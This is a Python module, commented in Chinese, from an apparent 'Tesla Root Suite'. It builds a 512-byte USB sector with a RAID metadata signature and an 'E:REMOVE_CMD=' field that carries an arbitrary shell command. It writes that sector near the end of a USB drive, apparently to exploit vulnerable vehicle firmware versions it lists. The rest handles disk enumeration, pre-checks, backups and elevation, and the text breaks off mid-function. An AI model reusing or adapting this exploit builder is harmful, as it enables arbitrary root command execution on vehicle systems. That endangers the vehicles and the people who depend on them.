#!/usr/bin/env python3
"""Tesla Root Suite 核心逻辑：负载构造、U 盘枚举与预检（512B / 4Kn）、备份索引、离线镜像、提权调用。"""
from __future__ import annotations

import base64
import copy
import hashlib
import json
import os
import platform
import re
import shlex
import shutil
import subprocess
import sys
import tempfile
import threading
import time
from pathlib import Path

import runtime_paths as rpaths

ROOT = rpaths.BUNDLE_ROOT                 # 只读资源根（源码运行时即仓库根；冻结包为 sys._MEIPASS）
HELPER_PATH = ROOT / "helper.py"          # 仅源码运行用；冻结包走 `<exe> --helper`（见 run_privileged_helper）
BACKUP_ROOT = rpaths.data_root() / "backups"   # 可写数据根：源码=仓库根，冻结包=用户数据目录 / TESLA_ROOT_DATA

SECTOR_SIZE = 512                          # 负载粒度：始终是一个 512 字节的 REMOVE_CMD 扇区
SUPPORTED_BLOCK_SIZES = (512, 4096)        # 设备逻辑块大小：512B 传统盘 或 4Kn 盘
# 仓库规定的 24 字节 ASCII 签名（末尾带一个空格）
SIGNATURE = b"Intel Raid ISM Cfg Sig. "
SIGNATURE_LEN = len(SIGNATURE)  # 24
SEPARATOR = b"\n"
VAR_PREFIX = b"E:REMOVE_CMD="
PREFIX = SIGNATURE + SEPARATOR + VAR_PREFIX  # 38 字节
MAX_COMMAND_BYTES = SECTOR_SIZE - len(PREFIX)  # 474 字节

DEFAULT_COMMAND = '/bin/sh -c "printf usb-cmd-ok >/run/usb-cmd-marker"'
MARKER_PATH = "/run/usb-cmd-marker"
MARKER_CONTENT = "usb-cmd-ok"
FIXED_IN = "2026.38.5.13"
TESTED_IN = "2026.26.6.5 / 2026.26.200.11 / 2026.26.300.12"


# --------------------------------------------------------------------------- #
# 负载构造
# --------------------------------------------------------------------------- #
def validate_command(command: str):
    """校验命令并返回 (ascii_bytes, error)。"""
    if not isinstance(command, str) or command == "":
        return b"", "命令不能为空"
    for ch in command:
        code = ord(ch)
        if code in (0x0A, 0x0D):
            return b"", "命令不能包含换行符（会破坏扇区里的属性行）"
        if code < 0x20 or code > 0x7E:
            return b"", f"命令只能包含可打印 ASCII 字符（发现 U+{code:04X}）"
    raw = command.encode("ascii")
    if len(raw) > MAX_COMMAND_BYTES:
        return b"", f"命令过长：{len(raw)} 字节，最多 {MAX_COMMAND_BYTES} 字节"
    return raw, None


def build_payload(command: str):
    """按仓库格式构造 512 字节扇区，返回 (payload, layout)。"""
    raw, error = validate_command(command)
    if error:
        raise ValueError(error)
    body = PREFIX + raw
    payload = body + bytes(SECTOR_SIZE - len(body))
    layout = {
        "signature_bytes": SIGNATURE_LEN,
        "lf_bytes": 1,
        "variable_bytes": len(VAR_PREFIX),
        "command_bytes": len(raw),
        "padding_bytes": SECTOR_SIZE - len(body),
        "total_bytes": SECTOR_SIZE,
        "command_offset": len(PREFIX),
        "sha256": hashlib.sha256(payload).hexdigest(),
    }
    return payload, layout


# --------------------------------------------------------------------------- #
# 设备预检
# --------------------------------------------------------------------------- #
def human_size(n: int) -> str:
    n = float(n or 0)
    units = ["B", "KB", "MB", "GB", "TB", "PB"]
    idx = 0
    while n >= 1000 and idx < len(units) - 1:
        n /= 1000.0
        idx += 1
    if idx == 0:
        return f"{int(n)} B"
    return f"{n:.1f} {units[idx]}"


def payload_location(total_bytes: int, block_size: int) -> dict:
    """计算 N-2 载荷落点。

    语义固定为「512 字节单位的总扇区数 - 2」，即 offset = (total_bytes // 512 - 2) * 512；
    落点所在的那个逻辑块（block_size 字节）是实际读写的单位，in_block 是载荷在块内的偏移。
    512B 设备上 block_offset == offset、in_block == 0、lba_block == target_sector。
    """
    bs = int(block_size or 0)
    if bs not in SUPPORTED_BLOCK_SIZES:
        raise ValueError(f"不支持的逻辑块大小：{bs}")
    total = int(total_bytes or 0)
    n512 = total // SECTOR_SIZE
    offset = max(0, n512 - 2) * SECTOR_SIZE
    block_offset = (offset // bs) * bs
    return {
        "total_sectors_512": n512,
        "target_sector": n512 - 2 if n512 > 2 else 0,
        "offset": offset,
        "block_size": bs,
        "block_offset": block_offset,
        "in_block": offset - block_offset,
        "lba_block": block_offset // bs,
    }


def evaluate_device(raw: dict) -> dict:
    """根据原始设备信息计算预检结果与最终是否可用（512 / 4096 逻辑块都支持）。"""
    sector = int(raw.get("sector_size") or 0)
    size = int(raw.get("size_bytes") or 0)
    scheme_raw = str(raw.get("scheme_raw") or "")
    # total_sectors / target_sector 一律是 512 字节单位，与 helper.py、meta.json 口径一致
    total_sectors = size // SECTOR_SIZE if size > 0 else 0
    size_aligned = sector in SUPPORTED_BLOCK_SIZES and size > 0 and size % sector == 0
    target = total_sectors - 2 if total_sectors > 2 else 0

    last_used = 0
    for part in raw.get("partitions") or []:
        off = int(part.get("offset") or 0)
        psize = int(part.get("size") or 0)
        if psize <= 0 or sector <= 0:
            continue
        end = (off + psize + SECTOR_SIZE - 1) // SECTOR_SIZE
        last_used = max(last_used, end)
    free_tail = max(0, total_sectors - last_used)

    scheme_label = {
        "FDisk_partition_scheme": "MBR",
        "GUID_partition_scheme": "GPT",
    }.get(scheme_raw, scheme_raw or "未知")

    external = bool(raw.get("external")) and not bool(raw.get("virtual"))
    check_ext = {
        "key": "external", "label": "外置 USB 设备", "ok": external,
        "detail": f"{raw.get('bus') or 'USB'} 总线",
    }

    if size_aligned and sector == 512:
        check_sec = {"key": "sector", "label": "512 B / 4Kn 逻辑扇区", "ok": True, "detail": "512 B / 扇区"}
    elif size_aligned and sector == 4096:
        check_sec = {"key": "sector", "label": "512 B / 4Kn 逻辑扇区", "ok": True,
                     "detail": "4096 B / 扇区（4Kn，整块读改写）"}
    elif sector in SUPPORTED_BLOCK_SIZES and not size_aligned:
        check_sec = {"key": "sector", "label": "512 B / 4Kn 逻辑扇区", "ok": False,
                     "detail": f"容量不是 {sector} 字节的整数倍"}
    else:
        check_sec = {"key": "sector", "label": "512 B / 4Kn 逻辑扇区", "ok": False,
                     "detail": f"当前 {sector} B，只支持 512 或 4096 B"}

    is_mbr = scheme_raw == "FDisk_partition_scheme"
    check_mbr = {
        "key": "mbr", "label": "MBR 分区表", "ok": is_mbr,
        "detail": "MBR (FDisk_partition_scheme)" if is_mbr else f"当前为 {scheme_label}（{scheme_raw or '未知'}）",
    }

    loc = payload_location(size, sector) if sector in SUPPORTED_BLOCK_SIZES and size > 0 else None
    block_start_512 = (loc["block_offset"] // SECTOR_SIZE) if loc else target
    tail_ok = (total_sectors > 2 and size_aligned and block_start_512 >= last_used
               and not raw.get("layout_unknown"))
    if tail_ok:
        check_tail = {"key": "tail", "label": "尾部未分配空间", "ok": True,
                      "detail": f"N-2 位于未分配区 · 末尾空闲 {human_size(free_tail * SECTOR_SIZE)}"}
    else:
        if total_sectors <= 2:
            detail = "设备容量过小"
        elif not size_aligned:
            detail = "需先满足 512 / 4Kn 逻辑扇区条件"
        elif raw.get("layout_unknown"):
            detail = "无法确认分区布局（缺少分区偏移信息），已拒绝写入"
        else:
            detail = f"N-2 所在逻辑块已被分区占用（末尾空闲 {human_size(free_tail * SECTOR_SIZE)}）"
        check_tail = {"key": "tail", "label": "尾部未分配空间", "ok": False, "detail": detail}

    checks = [check_ext, check_sec, check_mbr, check_tail]
    if raw.get("offline"):
        checks.append({"key": "offline", "label": "磁盘在线状态", "ok": False, "detail": "磁盘当前处于脱机状态"})
    if raw.get("readonly"):
        checks.append({"key": "readonly", "label": "磁盘可写状态", "ok": False, "detail": "磁盘当前为只读/写保护状态"})
    reasons = [f"{c['label']}：{c['detail']}" for c in checks if not c["ok"]]

    return {
        "id": raw["id"],
        "node": raw["node"],
        "raw_node": raw["raw_node"],
        "name": raw["name"],
        "bus": raw.get("bus") or "USB",
        "size_bytes": size,
        "size_human": human_size(size),
        "sector_size": sector,
        "scheme": scheme_label,
        "scheme_raw": scheme_raw,
        "total_sectors": total_sectors,           # 512 字节单位
        "target_sector": target,                  # 512 字节单位
        "target_offset": target * SECTOR_SIZE if target else None,
        "payload_location": loc,
        "last_used_sector": last_used,            # 512 字节单位
        "free_tail_sectors": free_tail,           # 512 字节单位
        "free_tail_human": human_size(free_tail * SECTOR_SIZE),
        "mounted": bool(raw.get("mounted")),
        "mount_points": list(raw.get("mount_points") or []),
        "eligible": all(c["ok"] for c in checks),
        "checks": checks,
        "reasons": reasons,
    }


# --------------------------------------------------------------------------- #
# Windows 错误诊断（写保护 / 设备占用 / 4Kn 参数错误 / 虚标容量）
# --------------------------------------------------------------------------- #
WIN32_ERROR_TEXT = {
    5: "拒绝访问（需以管理员身份运行）",
    19: "U 盘写保护（物理锁开关打开，或卷被挂成只读）",
    21: "设备未就绪（U 盘被拔出或未被识别）",
    23: "数据校验错误（U 盘有坏块）",
    32: "设备被占用（关掉资源管理器里该 U 盘窗口或杀毒软件后重试）",
    87: "参数错误（扇区大小不匹配，多半是 4Kn 盘或未按整块读写）",
    121: "信号灯超时（设备无响应）",
    1117: "设备 I/O 错误（U 盘可能损坏）",
}


def win32_error_text(code) -> str:
    try:
        code = int(code)
    except (TypeError, ValueError):
        return f"Win32 错误码 {code}"
    return WIN32_ERROR_TEXT.get(code, f"Win32 错误码 {code}")


def diagnose_windows_error(code=None, stage: str = "") -> str:
    """按 Win32 错误码给出中文处理建议；stage=readback 时额外提示虚标容量。"""
    text = win32_error_text(code) if code is not None else "未知错误"
    try:
        code_int = int(code) if code is not None else None
    except (TypeError, ValueError):
        code_int = None
    hints = {
        5: "请右键以管理员身份运行，或确认 U 盘未被系统策略锁定。",
        19: "检查 U 盘侧面的写保护开关 / 读卡器锁，或换一个可写 U 盘。",
        21: "重新插拔 U 盘，确认磁盘管理中能看到该盘后重试。",
        23: "U 盘存在坏块，建议更换 U 盘。",
        32: "关闭资源管理器窗口 / 索引 / 杀毒软件对该盘的占用，或使用「卸载卷」后重试。",
        87: "4Kn 盘必须读整块、改尾部 512 字节、再整块写回；请确认使用的是本工具 1.1+ 的 helper。",
        121: "U 盘无响应，换 USB 口或更换 U 盘。",
        1117: "U 盘可能损坏；若多次出现在 N-2 附近，多为虚标容量盘。",
    }
    msg = text if not hints.get(code_int) else f"{text}。{hints[code_int]}"
    if stage == "readback":
        msg += "。回读不一致也可能是 U 盘容量虚标（末尾区块实际不可写），建议更换 U 盘后重试。"
    return msg


# --------------------------------------------------------------------------- #
# 平台枚举
# --------------------------------------------------------------------------- #
def platform_label() -> str:
    if platform.system() == "Darwin":
        ver = platform.mac_ver()[0] or platform.release()
        return f"macOS {ver} · {platform.machine()}"
    if platform.system() == "Windows":
        ver = platform.release() or ""
        try:
            build = sys.getwindowsversion().build
            if build >= 22000:
                ver = "11"
            elif build >= 10240 and not ver:
                ver = "10"
        except Exception:  # noqa: BLE001
            pass
        return f"Windows {ver} · {platform.machine()}".replace("Windows  ·", "Windows ·")
    if platform.system() == "Linux":
        return f"Linux {platform.release()} · {platform.machine()}"
    return f"{platform.system()} {platform.release()}"


def _mac_plist(args: list[str], timeout: int = 25):
    import plistlib
    proc = subprocess.run(args, capture_output=True, timeout=timeout)
    if proc.returncode != 0:
        msg = (proc.stderr or b"").decode("utf-8", "ignore").strip()
        raise RuntimeError(msg or f"{' '.join(args)} 执行失败")
    return plistlib.loads(proc.stdout)


def enumerate_macos() -> list[dict]:
    listing = _mac_plist(["diskutil", "list", "-plist"])
    devices: list[dict] = []
    for entry in listing.get("AllDisksAndPartitions", []) or []:
        did = entry.get("DeviceIdentifier") or ""
        if not re.fullmatch(r"disk\d+", did):
            continue
        content = entry.get("Content") or ""
        # 跳过 APFS 合成容器等虚拟盘
        if "APFSPhysicalStores" in entry or content.startswith("Apple_APFS"):
            continue
        try:
            info = _mac_plist(["diskutil", "info", "-plist", did])
        except Exception:
            continue
        bus = str(info.get("BusProtocol") or "")
        internal = bool(info.get("Internal"))
        removable = bool(info.get("RemovableMedia") or info.get("Removable")
                         or info.get("RemovableMediaOrExternalDevice"))
        virtual = str(info.get("VirtualOrPhysical") or "") == "Virtual" or "Disk Image" in bus
        external = (not internal) and (bus.upper().startswith("USB") or removable)
        if virtual or not external:
            continue

        partitions: list[dict] = []
        mount_points: list[str] = []
        layout_unknown = False
        for part in entry.get("Partitions", []) or []:
            pid = part.get("DeviceIdentifier") or ""
            if not pid:
                continue
            try:
                pinfo = _mac_plist(["diskutil", "info", "-plist", pid])
            except Exception:
                layout_unknown = True
                continue
            offset = pinfo.get("PartitionMapPartitionOffset")
            psize = pinfo.get("Size") or part.get("Size") or 0
            if offset is not None:
                partitions.append({"offset": int(offset), "size": int(psize)})
            elif int(psize or 0) > 0:
                # 拿不到分区起始偏移时无法证明 N-2 未被占用，宁可预检失败
                layout_unknown = True
            mount_point = pinfo.get("MountPoint") or ""
            if mount_point:
                mount_points.append(str(mount_point))

        raw = {
            "id": did,
            "node": str(info.get("DeviceNode") or f"/dev/{did}"),
            "raw_node": f"/dev/r{did}",
            "name": str(info.get("MediaName") or "").strip() or f"USB 磁盘 {did}",
            "bus": bus or "USB",
            "external": True,
            "virtual": False,
            "size_bytes": int(info.get("TotalSize") or entry.get("Size") or 0),
            "sector_size": int(info.get("DeviceBlockSize") or 0),
            "scheme_raw": str(info.get("Content") or content or ""),
            "partitions": partitions,
            "layout_unknown": layout_unknown,
            "mounted": bool(mount_points),
            "mount_points": sorted(set(mount_points)),
        }
        devices.append(evaluate_device(raw))
    return devices


def enumerate_linux() -> list[dict]:
    proc = subprocess.run(
        ["lsblk", "-J", "-b", "-o",
         "NAME,KNAME,PATH,SIZE,TYPE,RM,TRAN,LOG-SEC,PTTYPE,MODEL,SERIAL,MOUNTPOINT"],
        capture_output=True, text=True, timeout=20,
    )
    if proc.returncode != 0:
        raise RuntimeError((proc.stderr or "").strip() or "lsblk 执行失败")
    data = json.loads(proc.stdout or "{}")
    devices: list[dict] = []
    for disk in data.get("blockdevices", []) or []:
        if disk.get("type") != "disk":
            continue
        tran = str(disk.get("tran") or "").lower()
        rm_raw = disk.get("rm")
        removable = rm_raw is True or str(rm_raw) in ("1", "True", "true")
        if tran != "usb" and not removable:
            continue
        name = disk.get("kname") or disk.get("name") or ""
        sector = int(disk.get("log-sec") or 512)
        ptype = str(disk.get("pttype") or "").lower()
        scheme_raw = {"dos": "FDisk_partition_scheme", "gpt": "GUID_partition_scheme"}.get(ptype, disk.get("pttype") or "")
        partitions: list[dict] = []
        mount_points: list[str] = []
        layout_unknown = False

        def _collect_mounts(node: dict) -> None:
            mp = node.get("mountpoint") or ""
            if mp:
                mount_points.append(str(mp))
            for sub in node.get("children", []) or []:
                _collect_mounts(sub)

        for child in disk.get("children", []) or []:
            cname = child.get("kname") or child.get("name")
            try:
                start = int(Path(f"/sys/class/block/{cname}/start").read_text().strip())
                count = int(Path(f"/sys/class/block/{cname}/size").read_text().strip())
            except (OSError, ValueError):
                start, count = 0, 0
                layout_unknown = True
            if count > 0:
                partitions.append({"offset": start * 512, "size": count * 512})
            _collect_mounts(child)
        raw = {
            "id": name,
            "node": str(disk.get("path") or f"/dev/{name}"),
            "raw_node": str(disk.get("path") or f"/dev/{name}"),
            "name": str(disk.get("model") or "").strip() or f"USB 磁盘 {name}",
            "bus": "USB",
            "external": True,
            "virtual": False,
            "size_bytes": int(disk.get("size") or 0),
            "sector_size": sector,
            "scheme_raw": scheme_raw,
            "partitions": partitions,
            "layout_unknown": layout_unknown,
            "mounted": bool(mount_points),
            "mount_points": sorted(set(mount_points)),
        }
        devices.append(evaluate_device(raw))
    return devices


# --------------------------------------------------------------------------- #
# Windows 枚举（PowerShell Get-Disk / Get-Partition）
# --------------------------------------------------------------------------- #
_WIN_DISK_PS = r"""
$ErrorActionPreference = 'Stop'
$ProgressPreference = 'SilentlyContinue'
$result = $null
try {
  $out = @()
  foreach ($d in @(Get-Disk -ErrorAction Stop)) {
    $parts = @()
    $partsErr = $false
    try {
      foreach ($p in @(Get-Partition -DiskNumber ([int]$d.Number) -ErrorAction Stop)) {
        $parts += [pscustomobject]@{
          offset = [int64]$p.Offset
          size   = [int64]$p.Size
          letter = [string]$p.DriveLetter
          type   = [string]$p.Type
        }
      }
    } catch {
      # 无分区时 Get-Partition 可能抛 No MSFT_Partition objects found；其余异常标为布局未知
      if ($_.Exception.Message -notmatch 'No MSFT_Partition objects found') {
        $partsErr = $true
      }
    }
    $out += [pscustomobject]@{
      number         = [int]$d.Number
      name           = [string]$d.FriendlyName
      bus            = [string]$d.BusType
      size           = [int64]$d.Size
      sector         = [int]$d.LogicalSectorSize
      scheme         = [string]$d.PartitionStyle
      offline        = [bool]$d.IsOffline
      readonly       = [bool]$d.IsReadOnly
      layout_unknown = [bool]$partsErr
      partitions     = $parts
    }
  }
  $result = @{ ok = $true; disks = @($out) }
} catch {
  $result = @{ ok = $false; error = $_.Exception.Message }
}
$json = ConvertTo-Json -InputObject $result -Depth 7 -Compress
[System.IO.File]::WriteAllText('__OUT_FILE__', $json, (New-Object System.Text.UTF8Encoding($false)))
"""


def _powershell_exe() -> str:
    exe = shutil.which("powershell.exe") or shutil.which("powershell")
    if exe:
        return exe
    root = os.environ.get("SystemRoot") or r"C:\Windows"
    candidate = Path(root) / "System32" / "WindowsPowerShell" / "v1.0" / "powershell.exe"
    if candidate.exists():
        return str(candidate)
    raise RuntimeError("未找到 powershell.exe（Windows 10/11 系统自带）")


def _run_powershell(script: str, timeout: int = 45) -> str:
    encoded = base64.b64encode(script.encode("utf-16-le")).decode("ascii")
    proc = subprocess.run(
        [_powershell_exe(), "-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-EncodedCommand", encoded],
        capture_output=True, timeout=timeout,
    )
    if proc.returncode != 0:
        msg = (proc.stderr.decode("utf-8", "replace").strip()
               or proc.stdout.decode("utf-8", "replace").strip() or f"退出码 {proc.returncode}")
        raise RuntimeError(f"PowerShell 执行失败：{msg[:300]}")
    return proc.stdout.decode("utf-8-sig", "replace").strip()


def _to_int(value) -> int:
    try:
        return int(value)
    except (TypeError, ValueError):
        return 0


def parse_windows_disks(data) -> list[dict]:
    """把 PowerShell 输出的磁盘列表（dict / list）转换成设备字典列表，仅保留 USB 总线磁盘。"""
    if isinstance(data, dict):
        data = [data]
    if not isinstance(data, list):
        return []
    devices: list[dict] = []
    for disk in data:
        if not isinstance(disk, dict):
            continue
        raw_num = disk.get("number")
        if raw_num is None or isinstance(raw_num, bool):
            continue
        try:
            number = int(raw_num)
        except (TypeError, ValueError):
            continue
        if number < 0:
            continue
        bus = str(disk.get("bus") or "")
        if bus.upper() != "USB":
            continue
        raw_parts = disk.get("partitions") or []
        if isinstance(raw_parts, dict):
            raw_parts = [raw_parts]
        partitions: list[dict] = []
        mount_points: list[str] = []
        layout_unknown = bool(disk.get("layout_unknown"))
        if isinstance(raw_parts, list):
            for part in raw_parts:
                if not isinstance(part, dict):
                    continue
                psize = _to_int(part.get("size"))
                offset = _to_int(part.get("offset"))
                if psize > 0:
                    if offset > 0:
                        partitions.append({"offset": offset, "size": psize})
                    else:
                        layout_unknown = True
                letter = str(part.get("letter") or "").strip().rstrip(":\\").upper()
                if letter and len(letter) == 1 and letter.isalpha():
                    mount_points.append(letter + ":\\")
        scheme = str(disk.get("scheme") or "").upper()
        scheme_raw = {"MBR": "FDisk_partition_scheme", "GPT": "GUID_partition_scheme"}.get(scheme, scheme)
        node = "\\\\.\\PhysicalDrive%d" % number
        raw = {
            "id": "disk%d" % number,
            "node": node,
            "raw_node": node,
            "name": str(disk.get("name") or "").strip() or ("USB 磁盘 %d" % number),
            "bus": "USB",
            "external": True,
            "virtual": False,
            "size_bytes": _to_int(disk.get("size")),
            "sector_size": _to_int(disk.get("sector")),
            "scheme_raw": scheme_raw,
            "partitions": partitions,
            "layout_unknown": layout_unknown,
            "offline": bool(disk.get("offline")),
            "readonly": bool(disk.get("readonly")),
            "mounted": bool(mount_points),
            "mount_points": sorted(set(mount_points)),
        }
        devices.append(evaluate_device(raw))
    return devices


def enumerate_windows() -> list[dict]:
    # JSON 先写到临时文件再读取，避免控制台代码页把中文 / 特殊字符的型号名弄乱
    fd, out_path = tempfile.mkstemp(prefix="tesla_win_disks_", suffix=".json")
    os.close(fd)
    try:
        script = _WIN_DISK_PS.replace("__OUT_FILE__", out_path.replace("'", "''"))
        try:
            _run_powershell(script, timeout=45)
        except subprocess.TimeoutExpired as exc:
            raise RuntimeError("枚举磁盘超时（PowerShell Get-Disk）") from exc
        try:
            output = Path(out_path).read_text(encoding="utf-8-sig").strip()
        except OSError as exc:
            raise RuntimeError(f"读取 PowerShell 输出失败：{exc}") from exc
    finally:
        try:
            os.unlink(out_path)
        except OSError:
            pass
    if not output:
        raise RuntimeError("PowerShell 未返回磁盘信息")
    try:
        data = json.loads(output)
    except Exception as exc:  # noqa: BLE001
        raise RuntimeError(f"解析 PowerShell 输出失败：{exc}") from exc
    if not isinstance(data, dict) or not data.get("ok"):
        raise RuntimeError(str((data or {}).get("error") if isinstance(data, dict) else data) or "PowerShell 无法枚举磁盘")
    return parse_windows_disks(data.get("disks"))


def enumerate_devices() -> list[dict]:
    sysname = platform.system()
    if sysname == "Darwin":
        return enumerate_macos()
    if sysname == "Linux":
        return enumerate_linux()
    if sysname == "Windows":
        return enumerate_windows()
    raise RuntimeError(f"当前系统（{sysname}）暂不支持原始磁盘写入")


_cache_lock = threading.Lock()
_cache = {"t": 0.0, "devices": [], "error": None}


def safe_enumerate_devices(force: bool = False):
    """带 1 秒缓存的枚举，返回 (devices, error)。"""
    with _cache_lock:
        now = time.time()
        if not force and now - _cache["t"] < 1.0 and _cache["error"] is None:
            return copy.deepcopy(_cache["devices"]), _cache["error"]
        try:
            devices = enumerate_devices()
            error = None
        except Exception as exc:  # noqa: BLE001
            devices, error = [], f"枚举 USB 设备失败：{exc}"
        _cache.update(t=now, devices=devices, error=error)
        return copy.deepcopy(devices), error


# --------------------------------------------------------------------------- #
# 备份记录
# --------------------------------------------------------------------------- #
def load_backups(include_failed: bool = False) -> list[dict]:
    items: list[dict] = []
    if not BACKUP_ROOT.exists():
        return items
    for meta_file in BACKUP_ROOT.glob("*/meta.json"):
        try:
            meta = json.loads(meta_file.read_text(encoding="utf-8"))
        except Exception:
            continue
        if not include_failed and meta.get("status") not in ("written", "restored", "needs_restore"):
            continue
        meta["id"] = meta.get("id") or meta_file.parent.name
        backup_name = meta.get("backup_file")
        if backup_name:
            meta["original_file"] = str(meta_file.parent / Path(backup_name).name)
            meta["original_file_exists"] = Path(meta["original_file"]).exists()
        else:
            meta["original_file"] = None
            meta["original_file_exists"] = False
        items.append(meta)
    items.sort(key=lambda m: m.get("created_at") or "", reverse=True)
    return items


def find_active_backup(device: dict):
    """同一块 U 盘（同容量 + 同目标扇区 + 同型号名）是否已有未恢复的写入记录。"""
    for meta in load_backups():
        if meta.get("status") not in ("written", "needs_restore"):
            continue
        dev = meta.get("device") or {}
        if (dev.get("total_sectors") == device.get("total_sectors")
                and meta.get("sector") == device.get("target_sector")
                and (dev.get("name") or "") == (device.get("name") or "")):
            return meta
    return None


def read_json_file(path: Path):
    try:
        return json.loads(Path(path).read_text(encoding="utf-8"))
    except Exception:
        return None


# --------------------------------------------------------------------------- #
# 提权执行 helper
# --------------------------------------------------------------------------- #
def is_privileged() -> bool:
    """当前进程是否已有管理员 / root 权限。"""
    if platform.system() == "Windows":
        try:
            import ctypes
            return bool(ctypes.windll.shell32.IsUserAnAdmin())
        except Exception:  # noqa: BLE001
            return False
    try:
        return os.geteuid() == 0
    except AttributeError:
        return False


def elevation_info() -> dict:
    sysname = platform.system()
    if is_privileged():
        label = "已以管理员身份运行" if sysname == "Windows" else "已以 root 运行"
        return {"can_write": True, "method": "root", "label": label}
    if sysname == "Darwin":
        return {"can_write": True, "method": "osascript", "label": "写入时弹出 macOS 管理员授权"}
    if sysname == "Windows":
        return {"can_write": True, "method": "uac", "label": "写入时弹出 Windows UAC 管理员授权"}
    if sysname == "Linux":
        if shutil.which("pkexec"):
            return {"can_write": True, "method": "pkexec", "label": "写入时弹出 polkit 授权"}
        return {"can_write": False, "method": "none", "label": "需要 sudo 重新启动本工具"}
    return {"can_write": False, "method": "none", "label": "当前系统暂不支持"}


def _run_windows_elevated(base: list[str], timeout: int):
    """Windows：ShellExecuteExW(runas) 触发 UAC，等待管理员子进程退出并取回退出码。"""
    import ctypes
    from ctypes import wintypes

    class SHELLEXECUTEINFOW(ctypes.Structure):
        _fields_ = [
            ("cbSize", wintypes.DWORD),
            ("fMask", ctypes.c_ulong),
            ("hwnd", wintypes.HWND),
            ("lpVerb", wintypes.LPCWSTR),
            ("lpFile", wintypes.LPCWSTR),
            ("lpParameters", wintypes.LPCWSTR),
            ("lpDirectory", wintypes.LPCWSTR),
            ("nShow", ctypes.c_int),
            ("hInstApp", wintypes.HINSTANCE),
            ("lpIDList", ctypes.c_void_p),
            ("lpClass", wintypes.LPCWSTR),
            ("hkeyClass", wintypes.HKEY),
            ("dwHotKey", wintypes.DWORD),
            ("hIcon", wintypes.HANDLE),
            ("hProcess", wintypes.HANDLE),
        ]

    shell32 = ctypes.WinDLL("shell32", use_last_error=True)
    kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
    ole32 = ctypes.WinDLL("ole32", use_last_error=True)
    shell32.ShellExecuteExW.restype = wintypes.BOOL
    shell32.ShellExecuteExW.argtypes = [ctypes.POINTER(SHELLEXECUTEINFOW)]
    kernel32.WaitForSingleObject.restype = wintypes.DWORD
    kernel32.WaitForSingleObject.argtypes = [wintypes.HANDLE, wintypes.DWORD]
    kernel32.GetExitCodeProcess.restype = wintypes.BOOL
    kernel32.GetExitCodeProcess.argtypes = [wintypes.HANDLE, ctypes.POINTER(wintypes.DWORD)]
    kernel32.CloseHandle.restype = wintypes.BOOL
    kernel32.CloseHandle.argtypes = [wintypes.HANDLE]
    kernel32.TerminateProcess.restype = wintypes.BOOL
    kernel32.TerminateProcess.argtypes = [wintypes.HANDLE, wintypes.UINT]
    ole32.CoInitializeEx.restype = ctypes.c_long
    ole32.CoInitializeEx.argtypes = [ctypes.c_void_p, wintypes.DWORD]
    ole32.CoUninitialize.restype = None
    ole32.CoUninitialize.argtypes = []

    initialized = False
    try:
        hr = ole32.CoInitializeEx(None, 0x2)  # COINIT_APARTMENTTHREADED
        initialized = hr in (0, 1)  # S_OK / S_FALSE
    except Exception:  # noqa: BLE001
        initialized = False

    try:
        sei = SHELLEXECUTEINFOW()
        sei.cbSize = ctypes.sizeof(SHELLEXECUTEINFOW)
        # SEE_MASK_NOCLOSEPROCESS | SEE_MASK_FLAG_NO_UI | SEE_MASK_NO_CONSOLE
        sei.fMask = 0x00000040 | 0x00000400 | 0x00008000
        sei.lpVerb = "runas"
        sei.lpFile = base[0]
        sei.lpParameters = subprocess.list2cmdline(base[1:])
        sei.lpDirectory = str(ROOT)
        sei.nShow = 0  # SW_HIDE
        if not shell32.ShellExecuteExW(ctypes.byref(sei)):
            err = ctypes.get_last_error()
            if err == 1223:  # ERROR_CANCELLED —— 用户取消了 UAC 弹窗
                return 1, "已取消管理员授权"
            if err == 740:  # ERROR_ELEVATION_REQUIRED
                return 1, "系统拒绝提权请求（WinError 740）"
            return 1, f"无法启动管理员进程（WinError {err}）"
        if not sei.hProcess:
            return 1, "管理员进程未返回句柄"
        handle = sei.hProcess
        try:
            wait = kernel32.WaitForSingleObject(handle, int(max(1, timeout) * 1000))
            if wait == 0x00000102:  # WAIT_TIMEOUT
                killed = kernel32.TerminateProcess(handle, 1)
                if not killed:
                    return 1, "等待管理员操作超时（后台提权进程可能仍在运行，请勿立即拔出 U 盘）"
                return 1, "等待管理员操作超时"
            if wait == 0xFFFFFFFF:  # WAIT_FAILED
                err = ctypes.get_last_error()
                return 1, f"等待管理员进程失败（WinError {err}）"
            code = wintypes.DWORD(0)
            if not kernel32.GetExitCodeProcess(handle, ctypes.byref(code)):
                return 1, "无法读取管理员进程退出码"
            return int(code.value), ""
        finally:
            kernel32.CloseHandle(handle)
    finally:
        if initialized:
            try:
                ole32.CoUninitialize()
            except Exception:  # noqa: BLE001
                pass


def run_privileged_helper(args: list[str], timeout: int = 300):
    """以管理员权限运行 helper.py，返回 (returncode, message)。"""
    if getattr(sys, "frozen", False):
        # PyInstaller 冻结包：同一个可执行文件用 --helper 进入 helper.main()（见 app.main）
        base = [sys.executable, "--helper", *args]
    else:
        base = [sys.executable, str(HELPER_PATH), *args]
    if is_privileged():
        try:
            proc = subprocess.run(base, capture_output=True, text=True, timeout=timeout)
        except subprocess.TimeoutExpired:
            return 1, "执行超时"
        return proc.returncode, (proc.stderr or proc.stdout or "").strip()

    sysname = platform.system()
    if sysname == "Windows":
        return _run_windows_elevated(base, timeout)

    if sysname == "Darwin":
        cmdline = " ".join(shlex.quote(a) for a in base)
        escaped = (cmdline.replace("\\", "\\\\")
                   .replace('"', '\\"')
                   .replace("\n", "\\n")
                   .replace("\r", "\\r"))
        script = f'do shell script "{escaped}" with administrator privileges'
        try:
            proc = subprocess.run(["osascript", "-e", script], capture_output=True, text=True, timeout=timeout)
        except subprocess.TimeoutExpired:
            return 1, "请求管理员授权超时；也可关闭本工具后在终端运行 sudo python3 app.py"
        except OSError as exc:
            return 1, f"无法调用 macOS 系统授权（osascript）：{exc}；可在终端运行 sudo python3 app.py"
        if proc.returncode == 0:
            return 0, (proc.stdout or "").strip()
        err = (proc.stderr or proc.stdout or "").strip()
        if "User canceled" in err or "(-128)" in err:
            return 1, "已取消管理员授权"
        hint = "无法弹出系统授权；请在终端关闭本工具后运行 sudo python3 app.py"
        if err:
            return 1, f"{err}；{hint}"
        return 1, hint

    if sysname == "Linux" and shutil.which("pkexec"):
        try:
            proc = subprocess.run(["pkexec", *base], capture_output=True, text=True, timeout=timeout)
        except subprocess.TimeoutExpired:
            return 1, "请求管理员授权超时"
        if proc.returncode == 126:
            return 1, "已取消管理员授权"
